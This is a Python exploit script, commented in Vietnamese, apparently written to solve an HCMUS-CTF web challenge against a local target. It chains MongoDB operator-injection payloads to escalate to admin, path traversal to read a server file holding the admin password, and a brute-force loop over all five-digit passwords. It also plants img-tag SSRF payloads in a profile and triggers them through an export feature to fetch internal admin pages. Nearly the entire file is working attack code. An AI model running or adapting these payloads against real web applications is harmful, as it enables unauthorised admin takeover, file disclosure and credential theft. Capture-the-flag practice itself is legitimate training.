import requests
import re
from bs4 import BeautifulSoup

BASE_URL = "http://localhost:8888"  # Thay đổi thành URL mục tiêu
USERNAME = "attacker"
PASSWORD = "password123"

def exploit():
    session = requests.Session()

    # 1. Đăng ký tài khoản mới
    print(f"[+] Đăng ký người dùng '{USERNAME}'...")
    register_data = {'username': USERNAME, 'password': PASSWORD}
    session.post(f"{BASE_URL}/register", data=register_data)
    
    # 2. Đăng nhập
    print(f"[+] Đăng nhập với tư cách '{USERNAME}'...")
    session.post(f"{BASE_URL}/login", data={'username': USERNAME, 'password': PASSWORD})
    
    # 3. Lấy secret key của người dùng
    print("[+] Lấy secret key từ trang chỉnh sửa hồ sơ...")
    r = session.get(f"{BASE_URL}/user/{USERNAME}/edit")
    soup = BeautifulSoup(r.text, 'html.parser')
    secret_input = soup.find('input', {'name': 'secret'})
    if not secret_input:
        print("[-] Không tìm thấy trường secret key!")
        return
    
    secret_key = secret_input['value']
    print(f"[+] Secret key: {secret_key}")
    
    # 4. Khai thác MongoDB Operator Injection với nhiều payloads
    print("[+] Khai thác MongoDB Operator Injection...")
    
    # Tạo danh sách các payloads khác nhau để thử
    payloads = [
        # Payload 1: Dùng Unicode để bypass
        {
            "$where": "this.username === 'Dat2Phit'",
            "r\u03bfle": "admin",  # Greek letter 'ο' thay cho 'o'
            "secret": secret_key
        },
        # Payload 2: Dùng ký hiệu mảng
        {
            "$where": "this.username === 'Dat2Phit'",
            "['role']": "admin",
            "secret": secret_key
        },
        # Payload 3: Sử dụng $set operator
        {
            "$set": {"role": "admin"},
            "secret": secret_key
        },
        # Payload 4: Chỉnh sửa cấu trúc data
        {
            "data.role": "admin",
            "secret": secret_key
        }
    ]
    
    headers = {'Content-Type': 'application/json'}
    success = False
    
    for i, payload in enumerate(payloads):
        print(f"[+] Thử payload #{i+1}...")
        r = session.post(f"{BASE_URL}/user/{USERNAME}/edit", json=payload, headers=headers)
        print(f"[+] Kết quả injection: {r.status_code}")
        
        # 5. Đăng xuất và đăng nhập lại để áp dụng quyền mới
        print("[+] Đăng xuất...")
        session.get(f"{BASE_URL}/logout")
        
        print("[+] Đăng nhập lại...")
        session.post(f"{BASE_URL}/login", data={'username': USERNAME, 'password': PASSWORD})
        
        # 6. Kiểm tra xem đã có quyền admin chưa
        print("[+] Kiểm tra quyền admin...")
        r = session.get(f"{BASE_URL}/admin/users")
        
        if "User Management" in r.text:
            print(f"[SUCCESS] Payload #{i+1} đã nâng cấp thành công lên admin!")
            success = True
            break
        
        print(f"[-] Payload #{i+1} thất bại. Thử tiếp...")
    
    if success:
        # 7. Sử dụng Path Traversal để đọc file init.js
        print("[+] Sử dụng Path Traversal để đọc file init.js...")
        paths_to_try = [
            "../../app/utils/init.js",
            "../app/utils/init.js",
            "../../../app/utils/init.js",
            "../../../../app/utils/init.js"
        ]
        
        for path in paths_to_try:
            print(f"[+] Thử path: {path}")
            r = session.get(f"{BASE_URL}/admin/archive/{path}")
            if r.status_code == 200 and "Dat2Phit" in r.text:
                print(f"[SUCCESS] Đã đọc thành công file init.js với path: {path}")
                
                # Parse nội dung file để tìm mật khẩu Dat2Phit
                soup = BeautifulSoup(r.text, 'html.parser')
                content_elem = soup.find('textarea') or soup.find('pre') or soup.find('code')
                
                if content_elem:
                    content = content_elem.text
                    print("\n--- Nội dung file init.js ---\n")
                    print(content)
                    print("\n----------------------------\n")
                    
                    # Tìm mật khẩu trong log
                    password_match = re.search(r"Mật khẩu của admin 'Dat2Phit' là: (\d{5})", content)
                    if password_match:
                        admin_password = password_match.group(1)
                        print(f"[SUCCESS] Mật khẩu của Dat2Phit: {admin_password}")
                        
                        # 8. Đăng nhập với tài khoản Dat2Phit
                        print("[+] Đăng nhập với tài khoản Dat2Phit...")
                        session.get(f"{BASE_URL}/logout")  # Đăng xuất khỏi tài khoản hiện tại
                        session.post(f"{BASE_URL}/login", data={'username': 'Dat2Phit', 'password': admin_password})
                        
                        # 9. Lấy FLAG_1 từ trang chỉnh sửa của Dat2Phit
                        r = session.get(f"{BASE_URL}/user/Dat2Phit/edit")
                        soup = BeautifulSoup(r.text, 'html.parser')
                        flag_input = soup.find('input', {'name': 'secret'})
                        
                        if flag_input:
                            flag = flag_input.get('value')
                            print(f"[SUCCESS] FLAG_1: {flag}")
                            return flag
                        else:
                            print("[-] Không tìm thấy trường secret trong trang chỉnh sửa của Dat2Phit!")
                    else:
                        print("[-] Không tìm thấy mật khẩu trong nội dung file init.js!")
                else:
                    print("[-] Không tìm thấy nội dung file init.js trong phản hồi!")
                break
            else:
                print(f"[-] Path {path} không hoạt động. Status code: {r.status_code}")
        else:
            print("[-] Không thể đọc file init.js với các path đã thử!")
            
            # Thử truy cập các URL admin khác
            print("[+] Kiểm tra trang admin cache...")
            r = session.get(f"{BASE_URL}/admin/cache")
            
            if "Cache" in r.text:
                soup = BeautifulSoup(r.text, 'html.parser')
                cache_entries = soup.find_all('td')
                
                print("[+] Nội dung cache:")
                for entry in cache_entries:
                    print(entry.text[:100])
                    if "Dat2Phit" in entry.text:
                        print("[+] Tìm thấy thông tin về Dat2Phit trong cache!")
                        print(entry.text[:200])
                        
                        # Tiến hành brute force mật khẩu 5 chữ số
                        print("[+] Brute force mật khẩu 5 chữ số...")
                        for i in range(10000, 100000):
                            if i % 1000 == 0:
                                print(f"  ... đang thử {i}")
                            
                            r = session.post(f"{BASE_URL}/login", 
                                           data={'username': 'Dat2Phit', 'password': str(i)},
                                           allow_redirects=False)
                            
                            if r.status_code == 302 and '/index' in r.headers.get('Location', ''):
                                print(f"[SUCCESS] Mật khẩu của Dat2Phit: {i}")
                                
                                # Đăng nhập và lấy FLAG_1
                                session.post(f"{BASE_URL}/login", data={'username': 'Dat2Phit', 'password': str(i)})
                                r = session.get(f"{BASE_URL}/user/Dat2Phit/edit")
                                
                                soup = BeautifulSoup(r.text, 'html.parser')
                                flag_input = soup.find('input', {'name': 'secret'})
                                
                                if flag_input:
                                    flag = flag_input.get('value')
                                    print(f"[SUCCESS] FLAG_1: {flag}")
                                    return flag
                                break
                        break
    else:
        print("[+] Thử sử dụng SSRF để truy cập admin flag...")
        
        # Extract port from BASE_URL if available
        port_match = re.search(r':(\d+)', BASE_URL)
        port = port_match.group(1) if port_match else "80"
        
        # Try SSRF with various payloads
        ssrf_payloads = [
            f"<img src=\"http://localhost:{port}/admin/flag\">",
            f"<img src=\"http://127.0.0.1:{port}/admin/flag\">",
            f"<iMg src=\"http://localhost:{port}/admin/flag\">",
            f"<iMg src=\"http://127.0.0.1:{port}/admin/flag\">",
            f"[img]http://localhost:{port}/admin/flag[/img]"
        ]
        
        for i, ssrf_payload in enumerate(ssrf_payloads):
            print(f"[+] Thử SSRF payload #{i+1}: {ssrf_payload}")
            
            # Get fresh secret key
            r = session.get(f"{BASE_URL}/user/{USERNAME}/edit")
            soup = BeautifulSoup(r.text, 'html.parser')
            secret_key = soup.find('input', {'name': 'secret'})['value']
            
            edit_payload = {"about": ssrf_payload, "secret": secret_key}
            r = session.post(f"{BASE_URL}/user/{USERNAME}/edit", json=edit_payload, headers=headers)
            
            if r.status_code != 204:
                print(f"[-] Cập nhật payload SSRF thất bại. Status: {r.status_code}")
                continue
                
            print("[+] Kích hoạt SSRF thông qua export...")
            r = session.get(f"{BASE_URL}/user/{USERNAME}/export")
            
            # Check export response for flag
            if "HCMUS-CTF" in r.text:
                flag_match = re.search(r'HCMUS-CTF{[^}]+}', r.text)
                if flag_match:
                    print(f"[SUCCESS] FLAG_2 trong phản hồi export: {flag_match.group(0)}")
                    break
            
            # Kiểm tra trang lỗi
            print("[+] Kiểm tra trang lỗi...")
            r = session.get(f"{BASE_URL}/500")
            
            if "HCMUS-CTF" in r.text:
                flag_match = re.search(r'HCMUS-CTF{[^}]+}', r.text)
                if flag_match:
                    print(f"[SUCCESS] FLAG_2: {flag_match.group(0)}")
                    break
                    
            # Try accessing user_Dat2Phit in cache
            print("[+] Thử truy cập thông tin Dat2Phit trong cache trực tiếp...")
            ssrf_cache_payload = f"<img src=\"http://localhost:{port}/admin/cache\">"
            edit_cache_payload = {"about": ssrf_cache_payload, "secret": secret_key}
            session.post(f"{BASE_URL}/user/{USERNAME}/edit", json=edit_cache_payload, headers=headers)
            session.get(f"{BASE_URL}/user/{USERNAME}/export")
            
            # Check error page for cache info
            r = session.get(f"{BASE_URL}/500")
            if "user_Dat2Phit" in r.text:
                print("[+] Tìm thấy thông tin cache của Dat2Phit!")
                # Proceed with password bruteforce or extraction

if __name__ == "__main__":
    exploit()